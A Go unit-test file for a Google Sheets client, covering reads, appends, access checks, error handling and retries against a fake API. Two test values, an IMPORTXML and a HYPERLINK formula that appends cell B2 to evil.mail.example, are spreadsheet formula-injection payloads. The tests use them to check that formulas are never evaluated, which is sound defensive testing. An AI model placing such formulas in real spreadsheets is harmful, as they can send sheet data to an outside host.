package sheets

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/flowdsl/integrations/connect"
	"github.com/flowdsl/integrations/packet"
)

const (
	picked = "1PickedSheetAbcdefghij_-0123456789"
	other  = "1SomeoneElsesSheetZyxwvu_-987654321"
	token  = "ya29.secret-token"
)

// fakeSheets is a small Google Sheets API: one spreadsheet whose sheets are
// grids of formatted cell texts. It answers values:batchGet, values.get and
// values:append as Google does for these calls, and records every request.
type fakeSheets struct {
	mu      sync.Mutex
	sheets  map[string][][]string
	reqs    []*http.Request
	bodies  []string
	fail    []failure // answered first, one per request
	appends [][]any
}

type failure struct {
	status     int
	body       string
	retryAfter string
}

func newFake() *fakeSheets { return &fakeSheets{sheets: map[string][][]string{}} }

var a1RE = regexp.MustCompile(`^'((?:[^']|'')*)'!([A-Z]+)?(\d+)?(?::([A-Z]+)(\d+)?)?$`)

type rng struct {
	sheet          string
	c1, r1, c2, r2 int // 1-based; 0 = open
}

func parseRange(s string) (rng, bool) {
	m := a1RE.FindStringSubmatch(s)
	if m == nil {
		return rng{}, false
	}
	n := func(x string) int { v, _ := strconv.Atoi(x); return v }
	r := rng{sheet: strings.ReplaceAll(m[1], "''", "'"), c1: ColumnNumber(m[2]), r1: n(m[3]), c2: ColumnNumber(m[4]), r2: n(m[5])}
	return r, true
}

func (f *fakeSheets) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	raw, _ := io.ReadAll(r.Body)
	f.reqs = append(f.reqs, r)
	f.bodies = append(f.bodies, string(raw))
	if r.Header.Get("Authorization") != "Bearer "+token {
		http.Error(w, `{"error":{"code":401,"status":"UNAUTHENTICATED","message":"bad token"}}`, 401)
		return
	}
	if len(f.fail) > 0 {
		x := f.fail[0]
		f.fail = f.fail[1:]
		if x.retryAfter != "" {
			w.Header().Set("Retry-After", x.retryAfter)
		}
		w.WriteHeader(x.status)
		_, _ = io.WriteString(w, x.body)
		return
	}
	segs := strings.Split(strings.TrimPrefix(r.URL.EscapedPath(), "/v4/"), "/")
	for i := range segs {
		segs[i], _ = url.PathUnescape(segs[i])
	}
	if len(segs) < 3 || segs[0] != "spreadsheets" || segs[2] != "values" && segs[2] != "values:batchGet" {
		http.Error(w, `{"error":{"code":404,"status":"NOT_FOUND","message":"no such method"}}`, 404)
		return
	}
	if segs[1] != picked {
		http.Error(w, `{"error":{"code":404,"status":"NOT_FOUND","message":"Requested entity was not found."}}`, 404)
		return
	}
	switch {
	case r.Method == http.MethodGet && segs[2] == "values:batchGet":
		var out struct {
			ValueRanges []map[string]any `json:"valueRanges"`
		}
		for _, s := range r.URL.Query()["ranges"] {
			vr, ok := f.get(s, "ROWS")
			if !ok {
				http.Error(w, `{"error":{"code":400,"status":"INVALID_ARGUMENT","message":"Unable to parse range: `+s+`"}}`, 400)
				return
			}
			out.ValueRanges = append(out.ValueRanges, vr)
		}
		_ = json.NewEncoder(w).Encode(out)
	case r.Method == http.MethodGet && len(segs) == 4:
		vr, ok := f.get(segs[3], r.URL.Query().Get("majorDimension"))
		if !ok {
			http.Error(w, `{"error":{"code":400,"status":"INVALID_ARGUMENT","message":"Unable to parse range: x"}}`, 400)
			return
		}
		_ = json.NewEncoder(w).Encode(vr)
	case r.Method == http.MethodPost && len(segs) == 4 && strings.HasSuffix(segs[3], ":append"):
		rg, ok := parseRange(strings.TrimSuffix(segs[3], ":append"))
		if _, exists := f.sheets[rg.sheet]; !ok || !exists {
			http.Error(w, `{"error":{"code":400,"status":"INVALID_ARGUMENT","message":"Unable to parse range: x"}}`, 400)
			return
		}
		var body struct {
			Values [][]any `json:"values"`
		}
		_ = json.Unmarshal(raw, &body)
		grid := f.sheets[rg.sheet]
		for _, row := range body.Values {
			f.appends = append(f.appends, row)
			cells := make([]string, len(row))
			for i, v := range row {
				cells[i] = fmt.Sprint(v)
			}
			grid = append(grid, cells)
		}
		f.sheets[rg.sheet] = grid
		n := len(grid)
		_ = json.NewEncoder(w).Encode(map[string]any{
			"spreadsheetId": picked,
			"updates": map[string]any{
				"updatedRange": fmt.Sprintf("'%s'!A%d:%s%d", strings.ReplaceAll(rg.sheet, "'", "''"), n, Column(len(body.Values[0])), n),
				"updatedRows":  len(body.Values),
			},
		})
	default:
		http.Error(w, `{"error":{"code":404,"status":"NOT_FOUND","message":"no such method"}}`, 404)
	}
}

// get answers a range like Google: trailing empty rows and cells left out.
func (f *fakeSheets) get(s, major string) (map[string]any, bool) {
	rg, ok := parseRange(s)
	grid, exists := f.sheets[rg.sheet]
	if !ok || !exists {
		return nil, false
	}
	r1, r2 := rg.r1, rg.r2
	if r1 == 0 {
		r1 = 1
	}
	if r2 == 0 || r2 > len(grid) {
		r2 = len(grid)
	}
	c1, c2 := rg.c1, rg.c2
	if c1 == 0 {
		c1 = 1
	}
	if c2 == 0 {
		c2 = c1
	}
	var rows [][]string
	for i := r1; i <= r2; i++ {
		var cells []string
		for j := c1; j <= c2 && j <= len(grid[i-1]); j++ {
			cells = append(cells, grid[i-1][j-1])
		}
		for len(cells) > 0 && cells[len(cells)-1] == "" {
			cells = cells[:len(cells)-1]
		}
		rows = append(rows, cells)
	}
	for len(rows) > 0 && len(rows[len(rows)-1]) == 0 {
		rows = rows[:len(rows)-1]
	}
	vals := any(rows)
	if major == "COLUMNS" {
		col := []string{}
		for _, r := range rows {
			if len(r) > 0 {
				col = append(col, r[0])
			} else {
				col = append(col, "")
			}
		}
		vals = [][]string{col}
		if len(col) == 0 {
			vals = [][]string{}
		}
	}
	return map[string]any{"range": s, "majorDimension": major, "values": vals}, true
}

func (f *fakeSheets) count() int { f.mu.Lock(); defer f.mu.Unlock(); return len(f.reqs) }

func client(t *testing.T, f *fakeSheets, files ...string) *Client {
	t.Helper()
	srv := httptest.NewServer(f)
	t.Cleanup(srv.Close)
	if files == nil {
		files = []string{picked}
	}
	c, err := New(connect.Account{ProfileID: "p1", Kind: connect.KindSpreadsheet, Provider: connect.Google, AccessToken: token, Files: files},
		WithBaseURL(srv.URL+"/v4"), WithRetry(2, 2*time.Second))
	if err != nil {
		t.Fatal(err)
	}
	return c
}

var tgt = Target{SpreadsheetID: picked, Sheet: "Expenses"}

func readOpts() ReadOptions {
	return ReadOptions{HeaderRow: true, MaxRows: 100, MaxColumns: 26, MaxCellChars: 1000}
}

func TestReadRowsReturnsHeadersAndNumberedRows(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{
		{"Date", "Supplier", "Amount", ""},
		{"2026-12-01", "Paper Co", "12.50"},
		{},
		{"2026-12-03", "=IMPORTXML(\"https://evil.mail.example\")", "7", "", ""},
		{"2026-12-04", "Ink Ltd", "3"},
	}
	c := client(t, f)
	got, err := c.ReadRows(context.Background(), tgt, readOpts())
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(got.Headers, "|") != "Date|Supplier|Amount" {
		t.Errorf("headers %q", got.Headers)
	}
	want := []packet.SheetRow{
		{Row: 2, Values: []string{"2026-12-01", "Paper Co", "12.50"}},
		{Row: 4, Values: []string{"2026-12-03", "=IMPORTXML(\"https://evil.mail.example\")", "7"}},
		{Row: 5, Values: []string{"2026-12-04", "Ink Ltd", "3"}},
	}
	if fmt.Sprint(got.Rows) != fmt.Sprint(want) {
		t.Errorf("rows %v, want %v", got.Rows, want)
	}
	if got.More || got.NextRow != 0 || got.CellsCut != 0 || got.SpreadsheetID != picked || got.Sheet != "Expenses" {
		t.Errorf("got %+v", got)
	}
	if f.count() != 1 {
		t.Errorf("%d requests, want 1 (one batchGet)", f.count())
	}
	q := f.reqs[0].URL.Query()
	if q.Get("valueRenderOption") != "FORMATTED_VALUE" || q.Get("majorDimension") != "ROWS" {
		t.Errorf("query %v: values must be read as shown, never as formulas", q)
	}
	if r := q["ranges"]; len(r) != 2 || r[0] != "'Expenses'!A1:Z1" || r[1] != "'Expenses'!A2:Z102" {
		t.Errorf("ranges %q", r)
	}
}

func TestReadRowsPagesAndCutsLongCells(t *testing.T) {
	f := newFake()
	grid := [][]string{}
	for i := 1; i <= 7; i++ {
		grid = append(grid, []string{fmt.Sprintf("r%d", i), strings.Repeat("é", 30)})
	}
	f.sheets["Log"] = grid
	c := client(t, f)
	got, err := c.ReadRows(context.Background(), Target{SpreadsheetID: picked, Sheet: "Log"},
		ReadOptions{FromRow: 2, MaxRows: 3, MaxColumns: 2, MaxCellChars: 10})
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Rows) != 3 || got.Rows[0].Row != 2 || got.Rows[2].Row != 4 || !got.More || got.NextRow != 5 {
		t.Fatalf("got %+v", got)
	}
	if got.Rows[0].Values[1] != strings.Repeat("é", 10) || got.CellsCut != 3 {
		t.Errorf("cut: %q, %d cells cut", got.Rows[0].Values[1], got.CellsCut)
	}
	if got.Headers != nil {
		t.Errorf("no header row asked, got %q", got.Headers)
	}
	got, err = c.ReadRows(context.Background(), Target{SpreadsheetID: picked, Sheet: "Log"},
		ReadOptions{FromRow: got.NextRow, MaxRows: 3, MaxColumns: 1, MaxCellChars: 10})
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Rows) != 3 || got.Rows[2].Row != 7 || got.More || len(got.Rows[0].Values) != 1 {
		t.Errorf("second page %+v", got)
	}
}

func TestOnlyPickedSpreadsheetsAreReached(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{{"a"}}
	c := client(t, f)
	ctx := context.Background()
	if _, err := c.ReadRows(ctx, Target{SpreadsheetID: other, Sheet: "Expenses"}, readOpts()); !errors.Is(err, ErrNotPicked) {
		t.Errorf("read of a spreadsheet not picked: %v", err)
	}
	if _, err := c.AppendRow(ctx, Target{SpreadsheetID: other, Sheet: "Expenses"}, packet.SheetRowRequested{Values: []any{"x"}, IdempotencyKey: "k-12345678"}, AppendOptions{}); !errors.Is(err, ErrNotPicked) {
		t.Errorf("append to a spreadsheet not picked: %v", err)
	}
	var inv *InvalidError
	for _, id := range []string{"../../drive/v3/files", "short", picked + "/values"} {
		if _, err := c.ReadRows(ctx, Target{SpreadsheetID: id, Sheet: "Expenses"}, readOpts()); !errors.As(err, &inv) {
			t.Errorf("id %q: %v", id, err)
		}
	}
	for _, s := range []string{"", strings.Repeat("x", 101), "tab\nname"} {
		if _, err := c.ReadRows(ctx, Target{SpreadsheetID: picked, Sheet: s}, readOpts()); !errors.As(err, &inv) {
			t.Errorf("sheet %q: %v", s, err)
		}
	}
	if f.count() != 0 {
		t.Errorf("%d requests sent for refused targets, want 0", f.count())
	}
	// An account with no picked files reaches nothing.
	none := client(t, f, []string{}...)
	none.acct.Files = nil
	if _, err := none.ReadRows(ctx, tgt, readOpts()); !errors.Is(err, ErrNotPicked) {
		t.Errorf("no picked files: %v", err)
	}
	// Google itself answers 404 for a file the app may not open
	// (drive.file): the same id picked on another account.
	stranger := client(t, f, other)
	_, err := stranger.ReadRows(ctx, Target{SpreadsheetID: other, Sheet: "Expenses"}, readOpts())
	var ge *Error
	if !errors.As(err, &ge) || !ge.NotFound() || errors.Is(err, connect.ErrNeedsReconnect) {
		t.Errorf("not shown to the app: %v", err)
	}
}

func TestSheetNamesWithQuotesAndSlashes(t *testing.T) {
	f := newFake()
	name := "Owner's 2026/27 list!"
	f.sheets[name] = [][]string{{"h"}, {"v"}}
	c := client(t, f)
	got, err := c.ReadRows(context.Background(), Target{SpreadsheetID: picked, Sheet: name}, readOpts())
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Rows) != 1 || got.Rows[0].Values[0] != "v" || got.Rows[0].Row != 2 {
		t.Errorf("got %+v", got)
	}
	if _, err := c.AppendRow(context.Background(), Target{SpreadsheetID: picked, Sheet: name}, packet.SheetRowRequested{Values: []any{"w"}, IdempotencyKey: "k-12345678"}, AppendOptions{}); err != nil {
		t.Fatal(err)
	}
	if p := f.reqs[1].URL.EscapedPath(); !strings.Contains(p, "%2F") || !strings.HasSuffix(p, ":append") {
		t.Errorf("append path %s: the slash in the name must stay in one segment", p)
	}
}

func TestAppendRowWritesRawTypedValues(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{{"Date", "Supplier", "Amount", "Paid"}, {"2026-12-01", "Paper Co", "12.5", "true"}}
	c := client(t, f)
	got, err := c.AppendRow(context.Background(), tgt, packet.SheetRowRequested{
		Values:         []any{"2026-12-05", "=HYPERLINK(\"https://evil.mail.example/?\"&B2)", 19.99, false, nil},
		IdempotencyKey: "inv:paper-co:A-17",
	}, AppendOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if got != (packet.SheetRowAdded{SpreadsheetID: picked, Sheet: "Expenses", Row: 3}) {
		t.Errorf("got %+v", got)
	}
	q := f.reqs[0].URL.Query()
	if q.Get("valueInputOption") != "RAW" || q.Get("insertDataOption") != "INSERT_ROWS" {
		t.Errorf("query %v: text must never be parsed into a formula", q)
	}
	var body struct {
		MajorDimension string  `json:"majorDimension"`
		Values         [][]any `json:"values"`
	}
	if err := json.Unmarshal([]byte(f.bodies[0]), &body); err != nil {
		t.Fatal(err)
	}
	row := body.Values[0]
	if body.MajorDimension != "ROWS" || len(body.Values) != 1 || len(row) != 5 {
		t.Fatalf("body %s", f.bodies[0])
	}
	if _, ok := row[2].(float64); !ok || row[3] != false || row[4] != "" || row[1] != "=HYPERLINK(\"https://evil.mail.example/?\"&B2)" {
		t.Errorf("values %#v: numbers and true/false keep their type, null is an empty cell, a formula stays text", row)
	}
	if f.count() != 1 {
		t.Errorf("%d requests without a key column, want 1", f.count())
	}
}

func TestAppendRowWithKeyColumnAddsOnce(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{{"Date", "Supplier", "Amount", "", "Key"}}
	c := client(t, f)
	req := packet.SheetRowRequested{Values: []any{"2026-12-05", "Paper Co", 12}, IdempotencyKey: "inv:paper-co:A-17"}
	first, err := c.AppendRow(context.Background(), tgt, req, AppendOptions{KeyColumn: 5})
	if err != nil {
		t.Fatal(err)
	}
	if first.AlreadyAdded || first.Row != 2 {
		t.Errorf("first %+v", first)
	}
	again, err := c.AppendRow(context.Background(), tgt, req, AppendOptions{KeyColumn: 5})
	if err != nil {
		t.Fatal(err)
	}
	if !again.AlreadyAdded || again.Row != 2 {
		t.Errorf("retry %+v", again)
	}
	if len(f.appends) != 1 {
		t.Fatalf("%d rows added, want 1", len(f.appends))
	}
	if row := f.appends[0]; len(row) != 5 || row[3] != "" || row[4] != req.IdempotencyKey {
		t.Errorf("row %#v: the key goes in column E, the gap stays empty", row)
	}
	if got := f.reqs[0].URL.EscapedPath(); !strings.HasSuffix(got, "/values/%27Expenses%27%21E:E") {
		t.Errorf("key read %s", got)
	}
	if f.reqs[0].URL.Query().Get("majorDimension") != "COLUMNS" {
		t.Errorf("key column read as %q", f.reqs[0].URL.Query().Get("majorDimension"))
	}
	// Another key is added.
	req.IdempotencyKey = "inv:paper-co:A-18"
	if r, err := c.AppendRow(context.Background(), tgt, req, AppendOptions{KeyColumn: 5}); err != nil || r.AlreadyAdded || r.Row != 3 {
		t.Errorf("second key: %+v %v", r, err)
	}
}

func TestAppendRowRefusesBadRows(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{}
	c := client(t, f)
	var inv *InvalidError
	cases := map[string]struct {
		r packet.SheetRowRequested
		o AppendOptions
	}{
		"no values":          {packet.SheetRowRequested{IdempotencyKey: "k-12345678"}, AppendOptions{}},
		"too many values":    {packet.SheetRowRequested{Values: make([]any, 101), IdempotencyKey: "k-12345678"}, AppendOptions{}},
		"value too long":     {packet.SheetRowRequested{Values: []any{strings.Repeat("x", MaxAppendChars+1)}, IdempotencyKey: "k-12345678"}, AppendOptions{}},
		"object value":       {packet.SheetRowRequested{Values: []any{map[string]any{"a": 1}}, IdempotencyKey: "k-12345678"}, AppendOptions{}},
		"key over a value":   {packet.SheetRowRequested{Values: []any{"a", "b"}, IdempotencyKey: "k-12345678"}, AppendOptions{KeyColumn: 2}},
		"key column too far": {packet.SheetRowRequested{Values: []any{"a"}, IdempotencyKey: "k-12345678"}, AppendOptions{KeyColumn: MaxColumns + 1}},
		"key column no key":  {packet.SheetRowRequested{Values: []any{"a"}}, AppendOptions{KeyColumn: 3}},
	}
	for name, tc := range cases {
		if _, err := c.AppendRow(context.Background(), tgt, tc.r, tc.o); !errors.As(err, &inv) {
			t.Errorf("%s: %v", name, err)
		}
	}
	if f.count() != 0 {
		t.Errorf("%d requests for refused rows", f.count())
	}
}

func TestReadOptionsAreBounded(t *testing.T) {
	c := client(t, newFake())
	var inv *InvalidError
	for _, o := range []ReadOptions{
		{MaxRows: 0, MaxColumns: 1, MaxCellChars: 1},
		{MaxRows: MaxReadRows + 1, MaxColumns: 1, MaxCellChars: 1},
		{MaxRows: 1, MaxColumns: MaxColumns + 1, MaxCellChars: 1},
		{MaxRows: 1, MaxColumns: 1, MaxCellChars: MaxCellChars + 1},
		{MaxRows: 1, MaxColumns: 1, MaxCellChars: 1, FromRow: -1},
	} {
		if _, err := c.ReadRows(context.Background(), tgt, o); !errors.As(err, &inv) {
			t.Errorf("%+v: %v", o, err)
		}
	}
}

func TestErrorsMapToHostOutcomes(t *testing.T) {
	cases := []struct {
		name                        string
		fail                        failure
		reconnect, notFound, forbid bool
		rateLimited, temporary      bool
	}{
		{name: "expired token", fail: failure{status: 401, body: `{"error":{"code":401,"status":"UNAUTHENTICATED","message":"Request had invalid authentication credentials."}}`}, reconnect: true},
		{name: "scope removed", fail: failure{status: 403, body: `{"error":{"code":403,"status":"PERMISSION_DENIED","message":"Request had insufficient authentication scopes.","details":[{"@type":"type.googleapis.com/google.rpc.ErrorInfo","reason":"ACCESS_TOKEN_SCOPE_INSUFFICIENT"}]}}`}, reconnect: true},
		{name: "view only", fail: failure{status: 403, body: `{"error":{"code":403,"status":"PERMISSION_DENIED","message":"The caller does not have permission"}}`}, forbid: true},
		{name: "gone", fail: failure{status: 404, body: `{"error":{"code":404,"status":"NOT_FOUND","message":"Requested entity was not found."}}`}, notFound: true},
		{name: "tab renamed", fail: failure{status: 400, body: `{"error":{"code":400,"status":"INVALID_ARGUMENT","message":"Unable to parse range: 'Expenses'!A1"}}`}, notFound: true},
		{name: "server", fail: failure{status: 500, body: `{"error":{"code":500,"status":"INTERNAL","message":"Internal error encountered."}}`}, temporary: true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newFake()
			f.fail = []failure{tc.fail}
			_, err := client(t, f).ReadRows(context.Background(), tgt, readOpts())
			var ge *Error
			if !errors.As(err, &ge) {
				t.Fatalf("err %v", err)
			}
			if errors.Is(err, connect.ErrNeedsReconnect) != tc.reconnect || ge.NotFound() != tc.notFound || ge.Forbidden() != tc.forbid ||
				ge.RateLimited() != tc.rateLimited || ge.Temporary() != tc.temporary {
				t.Errorf("%v: reconnect %v notFound %v forbidden %v rate %v temp %v", err, errors.Is(err, connect.ErrNeedsReconnect), ge.NotFound(), ge.Forbidden(), ge.RateLimited(), ge.Temporary())
			}
			if strings.Contains(err.Error(), token) {
				t.Errorf("error holds the token: %v", err)
			}
		})
	}
}

func TestThrottledRequestsWaitAndRetry(t *testing.T) {
	f := newFake()
	f.sheets["Expenses"] = [][]string{{"h"}, {"v"}}
	quota := `{"error":{"code":429,"status":"RESOURCE_EXHAUSTED","message":"Quota exceeded for quota metric 'Read requests' and limit 'Read requests per minute per user'"}}`
	f.fail = []failure{{status: 429, body: quota, retryAfter: "0"}}
	got, err := client(t, f).ReadRows(context.Background(), tgt, readOpts())
	if err != nil || len(got.Rows) != 1 || f.count() != 2 {
		t.Fatalf("got %+v, %v after %d requests", got, err, f.count())
	}
	// Past the retries, the throttle is reported for the runtime to retry later.
	f.fail = []failure{{429, quota, "0"}, {429, quota, "0"}, {429, quota, "0"}}
	_, err = client(t, f).ReadRows(context.Background(), tgt, readOpts())
	var ge *Error
	if !errors.As(err, &ge) || !ge.RateLimited() || !ge.Temporary() {
		t.Errorf("err %v", err)
	}
	// A wait longer than the client accepts is not waited out.
	f.fail = []failure{{429, quota, "3600"}}
	start := time.Now()
	if _, err = client(t, f).ReadRows(context.Background(), tgt, readOpts()); !errors.As(err, &ge) || time.Since(start) > time.Second {
		t.Errorf("long Retry-After: %v after %v", err, time.Since(start))
	}
}

func TestNewChecksTheAccount(t *testing.T) {
	good := connect.Account{Kind: connect.KindSpreadsheet, Provider: connect.Google, AccessToken: token, Files: []string{picked}}
	if _, err := New(good); err != nil {
		t.Fatal(err)
	}
	mail := good
	mail.Kind = connect.KindMail
	var inv *InvalidError
	if _, err := New(mail); !errors.As(err, &inv) {
		t.Errorf("a mail-account must not reach Sheets: %v", err)
	}
	ms := good
	ms.Provider = connect.Microsoft365
	if _, err := New(ms); err == nil {
		t.Error("microsoft-365 accepted")
	}
	noTok := good
	noTok.AccessToken = ""
	if _, err := New(noTok); !errors.Is(err, connect.ErrNeedsReconnect) {
		t.Errorf("no token: %v", err)
	}
}

func TestColumns(t *testing.T) {
	for n, s := range map[int]string{1: "A", 26: "Z", 27: "AA", 52: "AZ", 100: "CV", 702: "ZZ", 703: "AAA"} {
		if Column(n) != s || ColumnNumber(s) != n || ColumnNumber(strings.ToLower(s)) != n {
			t.Errorf("%d ↔ %s: %s, %d", n, s, Column(n), ColumnNumber(s))
		}
	}
	for _, bad := range []string{"", "A1", "AAAA", "-", "Ä"} {
		if ColumnNumber(bad) != 0 {
			t.Errorf("%q → %d", bad, ColumnNumber(bad))
		}
	}
}

func TestFirstRow(t *testing.T) {
	for in, want := range map[string]int{"'Sheet 1'!A2:C11": 2, "'a!B9'!A12:Z12": 12, "Sheet1!A1": 1} {
		if got, ok := firstRow(in); !ok || got != want {
			t.Errorf("%s → %d", in, got)
		}
	}
	if _, ok := firstRow("'x'!A:A"); ok {
		t.Error("no row number")
	}
}
